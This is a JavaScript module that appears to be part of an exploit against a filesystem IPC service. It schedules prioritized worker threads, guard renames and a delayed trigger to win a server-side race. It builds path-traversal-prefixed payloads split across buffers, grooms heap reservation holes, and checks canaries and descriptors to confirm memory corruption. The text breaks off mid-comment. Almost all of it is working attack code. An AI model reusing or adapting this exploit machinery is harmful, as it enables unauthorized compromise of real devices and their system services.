import coreRuntime from "../runtime.mjs";
import {DEFAULT_TRIGGER_DELAY_NS, describeDose, learnPinCost} from "../config.mjs";

const {
    FRAME_SENTINEL,
    MCPY,
    SEND,
    SETB,
    SIGNAL,
    SLEEP,
    TICK,
    WAIT,
    allocPage,
    checkWindow,
    closeHandle,
    cmifReply,
    collectSpans,
    extractRoleTimings,
    prepPacket,
    qualifyOverlap,
    read32,
    read64,
    read8,
    readAllocationCounters,
    readFrameResult,
    roleSendCode,
    sendIPC,
    ticksToUs,
    write32,
    write64,
    write8,
    writeStr,
    writeXDesc
} = coreRuntime;

// ----- Wave planning and configuration -----

/** Check that marker content and its terminator fit in the payload fragments. */
function isValidMarkerRange(markerOffset, contentLength, trailingBytes, payloadLimit) {
    if (!Number.isSafeInteger(markerOffset) || !Number.isSafeInteger(contentLength) ||
        !Number.isSafeInteger(trailingBytes) || !Number.isSafeInteger(payloadLimit)) {
        return false;
    }

    if (markerOffset < 4 || contentLength < 0 || trailingBytes < 0 || payloadLimit < 0) {
        return false;
    }

    const payloadEnd = markerOffset + contentLength + trailingBytes;
    return Number.isSafeInteger(payloadEnd) && payloadEnd <= payloadLimit;
}

/**
 * Roles a wave launches, in priority order: index 0 gets the highest priority.
 *
 * The candidate-read slot is only added when a wave asks for it, and it is inserted just before
 * the trigger so the trigger stays last with the lowest priority. Every other role keeps its
 * index.
 */
export function rolesForWave(config, includeCandidateRead) {
    var base = config.workerRoles.slice();

    if (!includeCandidateRead) {
        return base;
    }

    var role = config.CANDIDATE_READ_ROLE;

    if (base.indexOf(role) >= 0) {
        return base;
    }

    var triggerAt = base.indexOf(12);

    if (triggerAt < 0) {
        return base.concat([role]);
    }

    return base.slice(0, triggerAt).concat([role], base.slice(triggerAt));
}

/** Build one worker plan per role: the packet, the handle and the frame steps it sends. */
export function buildPlans(input) {
    const config = input.config;
    const REQ = input.REQ;
    const clearPkt = input.clearPkt;
    const gates = input.gates;
    const pinPkt = input.pinPkt;
    const prePkt = input.prePkt;
    const roleHandles = input.roleHandles;
    const rootSession = input.rootSession;
    const triggerBuf = input.triggerBuf;
    /* SLEEP takes nanoseconds; the frozen trigger delay is the production default. */
    const triggerDelayNs = DEFAULT_TRIGGER_DELAY_NS;
    var plans = [];

    var candidateReadRole = config.CANDIDATE_READ_IN_WAVE === true
        ? config.CANDIDATE_READ_ROLE : -1;
    /*
     * The guard list owns the dose, so the step lists read it instead of naming slots. The last
     * entry is the one that raises the guard gate: it has the largest delay, so every other
     * guard has queued its rename by the time the trigger is released.
     */
    var guardRoles = Array.isArray(config.GUARD_ROLES) ? config.GUARD_ROLES : [10, 11];
    var guardDelays = Array.isArray(config.guardDelays) ? config.guardDelays : [150000, 300000];
    var lastGuardRole = guardRoles[guardRoles.length - 1];

    for (var i = 0; i < 13; i++) {
        /*
         * The candidate-read slot keeps a real plan even though it is absent from
         * workerRoles: the frame has to carry its WAIT, SLEEP and SEND steps so the wave that
         * does launch it can find its send index and patch its handle.
         */
        if (config.workerRoles.indexOf(i) < 0 && i !== candidateReadRole) {
            plans.push([SLEEP(0)]);
            continue;
        }

        var steps = [WAIT(gates.masterGate)];

        var guardIndex = guardRoles.indexOf(i);

        /*
         * The candidate read waits for the same two gates as the trigger: the group release
         * that frees the reservation hole, then the guard signal that proves the guards have
         * taken their chunks. Only its delay separates it from the trigger.
         */
        if (i === candidateReadRole) {
            steps.push(WAIT(gates.groupReleasedGate));
            steps.push(WAIT(gates.guardLaunchedGate));
            steps.push(SLEEP(Number.isSafeInteger(config.CANDIDATE_READ_DELAY_NS) &&
                config.CANDIDATE_READ_DELAY_NS >= 0 ? config.CANDIDATE_READ_DELAY_NS : 0));
        } else if (guardIndex >= 0) {
            /*
             * A guard waits for the release that frees the reservation hole, then sleeps its
             * own delay. That delay is the guard's position in the dose: it spaces the renames
             * so each one is inside the module's handler, with its two path buffers live,
             * before the trigger asks for its own.
             */
            steps.push(WAIT(gates.groupReleasedGate));
            steps.push(SLEEP(guardDelays[guardIndex]));
        } else if (i < 10) {
            /*
             * Active roles W0-W6 use roleDelays to create server-side overlap.
             * When several workers are runnable on the shared core, priority determines
             * which gets CPU time first. The delays give Commit and Read a head start so
             * they can still be in flight when the guards and trigger run.
             */
            steps.push(SLEEP(config.roleDelays[i]));
        }

        /*
         * W12 has no start delay of its own: it waits for W9's release and W11's guard signal
         * before sampling the abort flags, then sleeps the configured trigger delay. That sleep is
         * the only knob that moves the trigger without moving anything else. Its lower priority
         * lets any higher-priority runnable worker run first on the pinned core.
         */
        if (i === 12) {
            steps.push(WAIT(gates.groupReleasedGate));
            steps.push(WAIT(gates.guardLaunchedGate));
            steps.push(SLEEP(triggerDelayNs));
            steps.push(MCPY(gates.spacingDecision,
                            gates.bottleneckFinished, 4));
            steps.push(WAIT(gates.bottleneckDoneGate));
            steps.push(MCPY(gates.sampledCompleted,
                            gates.completedFlag, 4));
            steps.push(MCPY(gates.sampledEarlyHole,
                            gates.earlyHole, 4));
            steps.push(MCPY(0n, gates.sampledCompleted, 4));
            steps.push(MCPY(triggerBuf, gates.zeroByte, 0));
            steps.push(MCPY(0n, gates.sampledEarlyHole, 4));
            steps.push(MCPY(triggerBuf, gates.zeroByte, 0));
            steps.push(MCPY(0n, gates.spacingDecision, 4));
            steps.push(MCPY(triggerBuf, gates.zeroByte, 0));
        }

        // W9 (release): pin, clear, pre-release probes before its main send.
        if (i === 9) {
            steps.push(TICK(), SEND(pinPkt, rootSession), TICK());
            steps.push(TICK(), SEND(clearPkt, rootSession), TICK());
            steps.push(TICK(), SEND(prePkt, rootSession), TICK());
        }

        /*
         * The last guard samples the bottleneck state and raises the guard gate just before its
         * own send. The trigger holds the lowest priority on the pinned core, so the guard
         * queues its rename and blocks in the send before the trigger can run: the gate says
         * "every guard has reached its request", not "every guard has finished".
         */
        if (i === lastGuardRole) {
            steps.push(MCPY(gates.earlyHole,
                            gates.bottleneckFinished, 4));
            steps.push(SIGNAL(gates.guardLaunchedGate));
        }

        // Every worker: timestamp → send → timestamp.
        steps.push(TICK());
        steps.push(SEND(REQ[i], roleHandles[i]));
        steps.push(TICK());

        if (i === 1) {
            steps.push(SETB(gates.bottleneckFinished, 1));
            steps.push(SIGNAL(gates.bottleneckDoneGate));
        }

        if (i === 9) {
            steps.push(SIGNAL(gates.groupReleasedGate));
        }

        /*
         * The candidate-read role is not a scheduled worker: the flag it would raise is the
         * one the trigger samples for its no-abort guard, and a read that completes early
         * would abort the copy it exists to place. Nothing reads its per-role done flag
         * either, because it is not in workerRoles and therefore not in protectedRoles.
         */
        if (isScheduledWorker(i) && i !== candidateReadRole) {
            steps.push(SETB(gates.completedFlag, 1));
            steps.push(SETB(gates.roleDoneFlags + BigInt(i), 1));
        }

        plans.push(steps);
    }

    return plans;
}



/**
 * Build one copy step's payload and split it at SLOT_SIZE, the geometry both the shipped
 * trigger and the copy-sends frame use. The fixed PAYLOAD_BYTES pads the payload with inert
 * 0x42 filler, so every step sends the same number of chunks.
 */
function buildCopyPayloadPieces(tailBytes, config, markerOffset) {
    const fragmentRoles = Array.isArray(config.FRAGMENT_ROLES)
        ? config.FRAGMENT_ROLES : [2, 3, 4, 5];
    const maximumPayloadBytes = config.SLOT_SIZE * (fragmentRoles.length + 1);
    const fixedPayloadBytes = Number.isSafeInteger(config.PAYLOAD_BYTES) && config.PAYLOAD_BYTES > 0
        ? config.PAYLOAD_BYTES : 0;

    if (fixedPayloadBytes > 0 && fixedPayloadBytes % config.SLOT_SIZE !== 0) {
        return {configured: false, error: "payload-bytes-not-aligned"};
    }

    if (!Array.isArray(tailBytes) ||
        !isValidMarkerRange(markerOffset, tailBytes.length, 1, maximumPayloadBytes)) {
        return {configured: false, error: "marker-out-of-range"};
    }

    /*
     * The terminator sits right after the tail, so a fixed length only adds 0x42 filler
     * behind it. The copy stops at the NUL, so that filler never reaches the heap, and
     * every step of every attempt sends the same number of bytes.
     */
    const tailEnd = markerOffset + tailBytes.length;
    var payloadLen = fixedPayloadBytes > 0 ? Math.max(tailEnd + 1, fixedPayloadBytes) : tailEnd + 1;

    if (payloadLen > maximumPayloadBytes) {
        return {configured: false, error: "payload-bytes-too-large"};
    }

    var payload = new Array(payloadLen);
    for (var i = 0; i < payloadLen; i++) {
        payload[i] = 0x42;
    }
    payload[0] = 0x2F; payload[1] = 0x2E; payload[2] = 0x2E; payload[3] = 0x5C;
    for (var i = 0; i < tailBytes.length; i++) {
        payload[markerOffset + i] = tailBytes[i];
    }
    payload[tailEnd] = 0;

    var pieces = [];
    for (var at = 0; at < payload.length; at += config.SLOT_SIZE) {
        pieces.push(payload.slice(at, Math.min(at + config.SLOT_SIZE, payload.length)));
    }

    return {configured: true, pieces};
}

/** Encode eight consecutive payload bytes as one little-endian 64-bit word. */
function payloadWordAt(bytes, offset) {
    let low = 0;
    let high = 0;

    for (let i = 0; i < 4; i++) {
        low |= bytes[offset + i] << (i * 8);
        high |= bytes[offset + 4 + i] << (i * 8);
    }

    return (BigInt(high >>> 0) << 32n) | BigInt(low >>> 0);
}

/**
 * Write one payload piece into its chunk buffer.
 *
 * Every write primitive crosses the JS/loader boundary once per call, so the piece goes out
 * as 64-bit words: a 0x800 slot costs 256 calls, not 2048. The tail that does not fill a
 * word stays on write8 so the write stops exactly at the end of the piece.
 */
function writePieceToBuffer(buffer, bytes) {
    let offset = 0;

    for (; offset + 8 <= bytes.length; offset += 8) {
        write64(buffer + BigInt(offset), payloadWordAt(bytes, offset));
    }

    for (; offset < bytes.length; offset++) {
        write8(buffer + BigInt(offset), BigInt(bytes[offset]));
    }
}

/** Lay one copy step's bytes into the trigger and fragment buffers. */
export function configurePayload(tailBytes, input) {
    const config = input.config;
    const REQ = input.REQ;
    const fragmentBufs = input.fragmentBufs;
    const triggerBuf = input.triggerBuf;
    const markerOffset = input.markerOffset;
    const fragmentRoles = Array.isArray(config.FRAGMENT_ROLES)
        ? config.FRAGMENT_ROLES : [2, 3, 4, 5];
    const payload = buildCopyPayloadPieces(tailBytes, config, markerOffset);

    if (!payload.configured) {
        return payload;
    }

    const pieces = payload.pieces;

    /*
     * The plan names its spare roles explicitly; without a plan, every path slot the pieces do
     * not reach is a spare, which is the fixed four-role layout the production wave ships.
     */
    const spareRoles = Array.isArray(config.SPARE_PATH_ROLES) ? config.SPARE_PATH_ROLES
        : fragmentRoles.slice(pieces.length - 1);

    writePieceToBuffer(triggerBuf, pieces[0]);

    for (var piece = 1; piece < pieces.length; piece++) {
        const role = fragmentRoles[piece - 1];

        if (!Number.isInteger(role)) {
            return {configured: false, error: "payload-piece-without-role"};
        }

        writePieceToBuffer(fragmentBufs[piece - 1], pieces[piece]);
        writeXDesc(REQ[role], 8, fragmentBufs[piece - 1],
                   pieces[piece].length);
    }

    /*
     * A path shorter than the roles that could carry it leaves those roles with nothing to
     * carry, and their packets still hold the 0x800 descriptor written at setup. Left alone they
     * would append stale bytes to the path, so each spare role sends a single filler byte instead:
     * the role count and every gate stay exactly as they are.
     */
    for (const role of spareRoles) {
        /* Path slots start at role 2, so the buffer index is the slot minus two. */
        const buffer = fragmentBufs[role - 2];

        if (buffer !== undefined && buffer !== null) {
            writeXDesc(REQ[role], 8, buffer, 1);
        }
    }

    return {configured: true};
}

/**
 * Check that both paths of a pair resolve as absent, so neither rename can land on
 * an existing entry. The diagnostics stay in the result and never reach the log.
 */
export function checkPathPairQuiet(path0, size0, path1, size1, input) {
    const savedHandle = input.savedHandle;
    var controlPkt = allocPage(0x2000);
    var p0 = allocPage(0x1000);
    var p1 = allocPage(0x1000);
    writeStr(p0, path0);
    writeStr(p1, path1);
    prepPacket(controlPkt, (4 | (2 << 16)) >>> 0, 8,
               [[32, 0x49434653], [40, 5]]);
    writeXDesc(controlPkt, 8, p0, size0, 0);
    writeXDesc(controlPkt, 16, p1, size1, 1);
    var transport = Number(sendIPC(savedHandle, controlPkt)) >>> 0;
    var result = transport === 0
        ? Number(cmifReply(controlPkt).result) >>> 0 : 0xFFFFFFFF;
    var ok = transport === 0 && result === 0x202;

    if (input.returnDiagnostics === true) {
        return {ok: ok, transport: transport, result: result};
    }

    return ok;
}

function snapshotRenamePathBuffers(pathBuffers) {
    if (!pathBuffers) {
        return null;
    }

    var names = ["fillerSource", "fillerDestination",
        "guardSource", "guardDestination"];
    var snapshots = Object.create(null);
    for (var ni = 0; ni < names.length; ni++) {
        var name = names[ni];
        var spec = pathBuffers[name];

        if (!spec || spec.address == null || !Number.isFinite(spec.size)) {
            snapshots[name] = {available: false};
            continue;
        }

        var hash = 0x811C9DC5;
        var firstNul = -1;
        var firstDiff = null;
        for (var offset = 0; offset < spec.size; offset += 4) {
            var word = Number(read32(spec.address + BigInt(offset))) >>> 0;
            for (var byteIndex = 0; byteIndex < 4 &&
                offset + byteIndex < spec.size; byteIndex++) {
                var byte = (word >>> (byteIndex * 8)) & 0xFF;
                var absoluteIndex = offset + byteIndex;
                hash = Math.imul(hash ^ byte, 0x01000193) >>> 0;

                if (byte === 0 && firstNul < 0) {
                    firstNul = absoluteIndex;
                }

                var expectedByte = null;

                if (typeof spec.expected === "string") {
                    if (absoluteIndex < spec.expected.length) {
                        expectedByte = spec.expected.charCodeAt(absoluteIndex);
                    } else if (absoluteIndex === spec.expected.length &&
                        spec.expected.length < spec.size) {
                        expectedByte = 0;
                    }
                }

                if (expectedByte !== null && byte !== expectedByte &&
                    firstDiff === null) {
                    firstDiff = {offset: absoluteIndex,
                        expected: expectedByte, actual: byte};
                }
            }
        }
        snapshots[name] = {
            available: true,
            hash: hash >>> 0,
            size: spec.size,
            firstNul: firstNul,
            matchesExpected: firstDiff === null,
            firstDiff: firstDiff
        };
    }
    return snapshots;
}

function snapshotRenameDescriptors(REQ, pathBuffers, workerRoles) {
    if (!REQ || !pathBuffers) {
        return null;
    }

    var allRoles = [
        {role: 7, first: "fillerSource", second: "fillerDestination"},
        {role: 8, first: "fillerSource", second: "fillerDestination"},
        {role: 10, first: "guardSource", second: "guardDestination"},
        {role: 11, first: "guardSource", second: "guardDestination"}
    ];
    var roles = workerRoles
        ? allRoles.filter(function(r) {
            return workerRoles.indexOf(r.role) >= 0;
        })
        : allRoles;
    var output = [];
    var allMatch = true;
    for (var ri = 0; ri < roles.length; ri++) {
        var role = roles[ri];
        var record = {role: role.role, descriptors: []};
        var names = [role.first, role.second];
        for (var di = 0; di < 2; di++) {
            var offset = 8 + di * 8;
            var word0 = Number(read32(REQ[role.role] + BigInt(offset))) >>> 0;
            var word1 = Number(read32(REQ[role.role] + BigInt(offset + 4))) >>> 0;
            var spec = pathBuffers[names[di]];
            var address = BigInt(word1) |
                (BigInt((word0 >>> 12) & 0xF) << 32n) |
                (BigInt((word0 >>> 6) & 0x7) << 36n);
            var expectedAddress = spec ? BigInt(spec.address) : null;
            var expectedWord0 = spec
                ? (((spec.size << 16) |
                    (Number((expectedAddress >> 36n) & 0x7n) << 6) |
                    (Number((expectedAddress >> 32n) & 0xFn) << 12) |
                    di) >>> 0)
                : null;
            var expectedWord1 = spec
                ? Number(expectedAddress & 0xFFFFFFFFn) >>> 0 : null;
            var descriptor = {
                word0: word0,
                word1: word1,
                index: word0 & 0x3F,
                size: word0 >>> 16,
                address: address,
                expectedIndex: di,
                expectedSize: spec ? spec.size : null,
                expectedAddress: expectedAddress,
                expectedWord0: expectedWord0,
                expectedWord1: expectedWord1
            };
            descriptor.matchesExpected = Boolean(spec &&
                word0 === expectedWord0 && word1 === expectedWord1);

            if (!descriptor.matchesExpected) {
                allMatch = false;
            }

            record.descriptors.push(descriptor);
        }
        output.push(record);
    }
    return {allMatch: allMatch, roles: output};
}

/**
 * Snapshot the rename buffers and descriptors before a wave sends. A later
 * comparison can then tell a write that landed from a packet that got trampled.
 */
export function captureRenameInputState(REQ, pathBuffers, workerRoles) {
    return {
        buffers: snapshotRenamePathBuffers(pathBuffers),
        descriptors: snapshotRenameDescriptors(REQ, pathBuffers, workerRoles)
    };
}

/** Ask the save filesystem for the canary entry, which must still be a file. */
export function queryCanaryHealth(input) {
    const canaryPath = input.canaryPath;
    const savedHandle = input.savedHandle;
    const setupPath = input.setupPath;
    const setupPkt = input.setupPkt;
    writeStr(setupPath, canaryPath);
    prepPacket(setupPkt, (4 | (1 << 16)) >>> 0, 8, []);
    writeXDesc(setupPkt, 8, setupPath, canaryPath.length + 1);
    write32(setupPkt + 0x10n, 0x49434653n);
    write32(setupPkt + 0x18n, 7n);
    var transport = Number(sendIPC(savedHandle, setupPkt)) >>> 0;

    if (transport !== 0) {
        return { transport: transport, result: 0xFFFFFFFF, type: -1 };
    }

    var reply = cmifReply(setupPkt);
    var type = reply.result === 0
        ? (Number(read32(setupPkt + BigInt(reply.data))) >>> 0) : -1;
    return { transport: transport, result: reply.result, type: type };
}

/**
 * Split a byte sequence into its nul-write steps, the unit the copy waves use to
 * grow the path one field at a time.
 */
export function nulWrites(desired) {
    var last = -1;
    for (var i = desired.length - 1; i >= 0; i--) {
        if (desired[i] !== 0) {
            last = i;
            break;
        }
    }

    if (last + 1 >= desired.length) {
        throw new Error("nulWrites: needs trailing zero");
    }

    var ends = [last + 1];
    for (var end = last; end >= 0; end--) {
        if (desired[end] === 0) {
            ends.push(end);
        }
    }
    return ends.map(function(end) {
        var bytes = [];
        for (var i = 0; i < end; i++) {
            bytes.push(desired[i] || 0x42);
        }
        return { end: end, bytes: bytes };
    });
}

// ----- Wave result analysis -----

/**
 * Read a joined wave back and decide every gate in one place.
 *
 * The order follows the evidence: overlap spans first, then the W9 support replies, then the
 * heap counters, then each role's result. The `checkWindow` call at the end turns that evidence
 * into named gates, so a rejection names the check that failed.
 *
 * Returns the gate verdict, the pin handle the next wave has to reuse, and the counter vectors
 * the timing fit reads.
 */
export function analyzeWave(profile, wave, waveData, group, createPinThisWave, input) {
    const config = input.config;
    const REQ = input.REQ;
    const clearPkt = input.clearPkt;
    const clearSendIndex = input.clearSendIndex;
    const gates = input.gates;
    let pinFirstWaveQualified = input.pinFirstWaveQualified;
    let pinHandle = input.pinHandle;
    const pinPkt = input.pinPkt;
    const pinSendIndex = input.pinSendIndex;
    const pktBuf = input.pktBuf;
    const prePkt = input.prePkt;
    const preSendIndex = input.preSendIndex;
    const rootSession = input.rootSession;
    const sendIndices = input.sendIndices;
    const canaryPath = input.canaryPath;
    const savedHandle = input.savedHandle;
    const setupPath = input.setupPath;
    const setupPkt = input.setupPkt;
    var renameInputDiagnostics = null;

    if (input.renamePathBuffers && input.renameInputBefore) {
        var renameBufferAfter = snapshotRenamePathBuffers(input.renamePathBuffers);
        var renameBufferNames = ["fillerSource", "fillerDestination",
            "guardSource", "guardDestination"];
        var changedRenameBuffers = [];
        var unexpectedRenameBuffers = [];
        for (var rbi = 0; rbi < renameBufferNames.length; rbi++) {
            var bufferName = renameBufferNames[rbi];
            var beforeBuffer = input.renameInputBefore.buffers?.[bufferName];
            var afterBuffer = renameBufferAfter?.[bufferName];

            if (!beforeBuffer?.available || !afterBuffer?.available) {
                unexpectedRenameBuffers.push(bufferName + ":unavailable");
                continue;
            }

            if (beforeBuffer.hash !== afterBuffer.hash) {
                changedRenameBuffers.push(bufferName);
            }

            if (!beforeBuffer.matchesExpected || !afterBuffer.matchesExpected) {
                var mismatch = !afterBuffer.matchesExpected
                    ? afterBuffer.firstDiff : beforeBuffer.firstDiff;
                unexpectedRenameBuffers.push(bufferName + "@" +
                    (mismatch ? mismatch.offset : "unknown"));
            }
        }
        var descriptorSnapshot = input.renameInputBefore.descriptors;
        renameInputDiagnostics = {
            before: input.renameInputBefore.buffers,
            after: renameBufferAfter,
            changedBuffers: changedRenameBuffers,
            unexpectedBuffers: unexpectedRenameBuffers,
            descriptors: descriptorSnapshot,
            descriptorsOk: Boolean(descriptorSnapshot?.allMatch),
            buffersUnchanged: changedRenameBuffers.length === 0,
            buffersMatchExpected: unexpectedRenameBuffers.length === 0
        };
    }

    var canonicalResultCode = function(result) {
        var raw = Number(result) >>> 0;
        return raw === 0xFFFFFFFF ? raw : raw & 0x3FFFFF;
    };
    var spans = collectSpans(waveData.frames, sendIndices, config.roleLabels);
    var trigSpan = null;
    for (var si = 0; si < spans.length; si++) {
        if (spans[si].name === "trigger") {
            trigSpan = spans[si];
        }
    }
    var overlap = qualifyOverlap(spans, trigSpan, config.overlapRoles,
                                 config.throughRoles, config.heldRoles);
    var roleTimings = extractRoleTimings(spans, trigSpan);
    /*
     * The dose is what the guards held at the copy, not what the config asked for: a guard that
     * queued late or finished early under-delivers without failing any other gate.
     */
    var guardLabelList = (Array.isArray(config.GUARD_ROLES) ? config.GUARD_ROLES : [10, 11])
        .map(function(role) {
            return config.roleLabels[role];
        });
    var dose = describeDose({roleTimings: roleTimings, guardLabels: guardLabelList});

    var scv = Number(read32(gates.sampledCompleted)) >>> 0;
    var sev = Number(read32(gates.sampledEarlyHole)) >>> 0;
    var ssv = Number(read32(gates.spacingDecision)) >>> 0;
    var triggerAborted = scv !== 0 || sev !== 0 || ssv !== 0;

    var protectedDone = config.protectedRoles.filter(function(role) {
        return Number(read8(gates.roleDoneFlags + BigInt(role))) !== 0;
    }).length;

    var pinSent = roleSendCode(waveData.frames, 9, pinSendIndex) === 0;
    var pinReply;

    if (pinSent) {
        pinReply = cmifReply(pinPkt);
    } else {
        pinReply = { result: 0xFFFFFFFF, moves: [], copies: [] };
    }

    var pinShapeOk = pinReply.result === 0 && (!createPinThisWave ||
        (pinReply.copies.length === 0 && pinReply.moves.length === 1));

    if (createPinThisWave && pinShapeOk) {
        pinHandle = pinReply.moves[0];
    }

    if (createPinThisWave && !pinShapeOk) {
        for (var ph = 0; ph < pinReply.moves.length; ph++) {
            closeHandle(pinReply.moves[ph]);
        }
        for (var ph = 0; ph < pinReply.copies.length; ph++) {
            closeHandle(pinReply.copies[ph]);
        }
    }

    var clearReply;

    if (roleSendCode(waveData.frames, 9, clearSendIndex) === 0) {
        clearReply = cmifReply(clearPkt);
    } else {
        clearReply = { result: 0xFFFFFFFF };
    }

    var preReply;

    if (roleSendCode(waveData.frames, 9, preSendIndex) === 0) {
        preReply = cmifReply(prePkt);
    } else {
        preReply = { result: 0xFFFFFFFF };
    }

    var preStats = null;

    if (preReply.result === 0) {
        preStats = [];
        for (var pi = 0; pi < 16; pi++) {
            preStats.push(Number(read64(prePkt + BigInt(preReply.data + pi * 8))));
        }
    }

    var afterStats = readAllocationCounters(rootSession, pktBuf);
    var preReleaseUsed = group.held && preStats
        ? group.held[5] - preStats[5] : null;
    var preProbeStart = preSendIndex > 0
        ? readFrameResult(waveData.frames[9].frame, preSendIndex - 1)
        : FRAME_SENTINEL;
    var preProbeEnd = preSendIndex >= 0
        ? readFrameResult(waveData.frames[9].frame, preSendIndex + 1)
        : FRAME_SENTINEL;
    var preProbeTimingMeasured = preProbeStart !== FRAME_SENTINEL &&
        preProbeEnd !== FRAME_SENTINEL;
    var preProbeTiming = {
        startOffsetUs: preProbeTimingMeasured && trigSpan
            ? ticksToUs(preProbeStart - trigSpan.start) : null,
        durationUs: preProbeTimingMeasured
            ? ticksToUs(preProbeEnd - preProbeStart) : null
    };

    /*
     * W9 sends pin/clear/pre inside the race window, so their round trips sample the
     * server load at the critical moment. The TICK steps around each SEND already store
     * the timestamps, and this only reads them back.
     */
    var probeDurationUs = function(sendIndex) {
        if (sendIndex < 0) {
            return null;
        }

        var start = readFrameResult(waveData.frames[9].frame, sendIndex - 1);
        var end = readFrameResult(waveData.frames[9].frame, sendIndex + 1);

        if (start === FRAME_SENTINEL || end === FRAME_SENTINEL) {
            return null;
        }

        return ticksToUs(end - start);
    };
    var pinPersistentBytes = createPinThisWave && afterStats && group.before
        ? group.before[5] - afterStats[5] : null;

    /*
     * The pin-cost gate cannot stay a comparison against the file: on a build whose pin costs
     * another size, the configured figure is wrong from the first wave and every wave would be
     * rejected on a number the run measures but can never match. The rule (two identical readings,
     * then locked) lives in config.mjs so it can be tested without a console.
     */
    var pinCostPrior = config.PINNING_ALLOCATION_BYTES;
    var pinCost = createPinThisWave
        ? learnPinCost(config, pinPersistentBytes)
        : {ok: true, learned: false, pending: false};
    var pinCostOk = pinCost.ok === true;
    var pinCostLearned = pinCost.learned === true;
    var pinCostPending = pinCost.pending === true;

    var restored = Boolean(afterStats && group.before &&
        Math.abs(afterStats[5] +
            (createPinThisWave ? config.PINNING_ALLOCATION_BYTES : 0) -
            group.before[5]) <= config.HEAP_JITTER_BYTES);

    var sendCodes = [];
    for (var ci = 0; ci < sendIndices.length; ci++) {
        sendCodes.push(roleSendCode(waveData.frames, ci, sendIndices[ci]));
    }
    var transportOk = sendCodes.filter(function(c) {
        return c === 0;
    }).length;
    var resultAt = function(index) {
        if (sendCodes[index] !== 0) {
            return 0xFFFFFFFF;
        }

        return Number(cmifReply(REQ[index]).result) >>> 0;
    };
    var typeAt = function(index, result) {
        if (result !== 0 || sendCodes[index] !== 0) {
            return -1;
        }

        var reply = cmifReply(REQ[index]);
        return Number(read32(REQ[index] + BigInt(reply.data))) >>> 0;
    };

    /*
     * A slot can be a guard or a filler depending on the dose, so the expected 0x202 reply is
     * driven by GUARD_ROLES: the filler list must not claim a slot the guard list already owns.
     * The path roles come from the payload layout, not from a fixed list, because a safe shot may
     * lend one of those slots to the dose.
     */
    var waveGuardRoles = config.GUARD_ROLES || [10, 11];
    var wavePathRoles = (Array.isArray(config.FRAGMENT_ROLES) ? config.FRAGMENT_ROLES : [2, 3, 4, 5])
        .concat(Array.isArray(config.SPARE_PATH_ROLES) ? config.SPARE_PATH_ROLES : []);

    var commitResult = resultAt(0);
    var readResult = resultAt(1);
    /*
     * The tail gate reads the roles that actually carry a path piece: a slot lent to the dose
     * answers with a rename's 0x202 instead of a tail, and a fixed list would fail by construction.
     */
    var tailResults = wavePathRoles.map(resultAt);
    var canaryResult = resultAt(6);
    var canaryType = typeAt(6, canaryResult);
    var triggerResult = resultAt(12);
    var fillerRoles = [7, 8].filter(function(role) {
        return config.workerRoles.indexOf(role) >= 0 &&
            waveGuardRoles.indexOf(role) < 0;
    });
    var fillerResults = fillerRoles.map(resultAt);
    var guardRoles = waveGuardRoles.filter(function(role) {
        return config.workerRoles.indexOf(role) >= 0;
    });
    var guardResults = guardRoles.map(resultAt);
    var health = queryCanaryHealth({canaryPath, savedHandle, setupPath, setupPkt});

    var canaryStart = readFrameResult(waveData.frames[6].frame, sendIndices[6] - 1);
    var canaryEnd = readFrameResult(waveData.frames[6].frame, sendIndices[6] + 1);
    var pinStart = readFrameResult(waveData.frames[9].frame, pinSendIndex - 1);
    var pinEnd = readFrameResult(waveData.frames[9].frame, pinSendIndex + 1);
    var pinWindowMeasured = createPinThisWave &&
        canaryStart !== FRAME_SENTINEL && canaryEnd !== FRAME_SENTINEL &&
        pinStart !== FRAME_SENTINEL && pinEnd !== FRAME_SENTINEL;
    var pinWindowOk = pinWindowMeasured &&
        canaryStart < pinStart && pinEnd < canaryEnd;
    var pinStartOffsetUs = pinWindowMeasured
        ? ticksToUs(pinStart - canaryStart) : null;
    var pinEndMarginUs = pinWindowMeasured
        ? ticksToUs(canaryEnd - pinEnd) : null;

    /*
     * The bottleneck read is the other span a pin can be measured against. The gate below
     * still uses the canary, because shortening the canary path would shorten the window the
     * pin has to fit inside. This figure is measurement only, so the logs can say whether
     * the two references agree before either one moves.
     */
    var bottleneckIndex = sendIndices[1];
    var bottleneckStart = bottleneckIndex >= 0
        ? readFrameResult(waveData.frames[1].frame, bottleneckIndex - 1) : FRAME_SENTINEL;
    var bottleneckEnd = bottleneckIndex >= 0
        ? readFrameResult(waveData.frames[1].frame, bottleneckIndex + 1) : FRAME_SENTINEL;
    var bottleneckWindowMeasured = createPinThisWave &&
        bottleneckStart !== FRAME_SENTINEL && bottleneckEnd !== FRAME_SENTINEL &&
        pinStart !== FRAME_SENTINEL && pinEnd !== FRAME_SENTINEL;
    var bottleneckWindowOk = bottleneckWindowMeasured &&
        bottleneckStart < pinStart && pinEnd < bottleneckEnd;
    var bottleneckStartOffsetUs = bottleneckWindowMeasured
        ? ticksToUs(pinStart - bottleneckStart) : null;
    var bottleneckEndMarginUs = bottleneckWindowMeasured
        ? ticksToUs(bottleneckEnd - pinEnd) : null;

    if (createPinThisWave) {
        pinFirstWaveQualified = pinShapeOk && pinWindowOk && pinCostOk && restored;
    }

    var changedPaths = [];

    if (canaryResult !== 0 || canaryType !== 1) {
        changedPaths.push("canary");
    }

    for (var fi = 0; fi < fillerResults.length; fi++) {
        if (canonicalResultCode(fillerResults[fi]) !== 0x202) {
            changedPaths.push(config.roleLabels[fillerRoles[fi]]);
        }
    }
    for (var gi = 0; gi < guardResults.length; gi++) {
        if (canonicalResultCode(guardResults[gi]) !== 0x202) {
            changedPaths.push(config.roleLabels[guardRoles[gi]]);
        }
    }

    var tailsExpected = tailResults.every(function(r) {
        return r !== 0xFFFFFFFF && (r & 0x3FFFFF) === 0x00320002;
    });
    // The group must be complete at the size it was opened with: openReservationGroupCycle
    // sizes every group from config.RESERVATION_GROUP_COUNT (falling back to 59), so the
    // completeness check tracks the same figure rather than a hardcoded 59.
    var reservationExpected = group.reserved === (config.RESERVATION_GROUP_COUNT || 59) &&
        group.failures.length === 0 && group.outer !== 0;
    var releaseWasSent = sendCodes[9] === 0;
    var isCacheCopyProfile = profile.indexOf("cache") === 0;
    var pathsExpected = fillerResults.every(function(r) {
        var canonical = canonicalResultCode(r);
        return canonical === 0x202 ||
            (isCacheCopyProfile && canonical === 0x2EEA02);
    }) && guardResults.every(function(r) {
        return canonicalResultCode(r) === 0x202;
    });

    var postCanaryHealthy = health.transport === 0 &&
        health.result === 0 && health.type === 1;
    var triggerCanonical = triggerResult & 0x3FFFFF;

    /*
     * The wave may carry one more role than the production list (the candidate read), so the
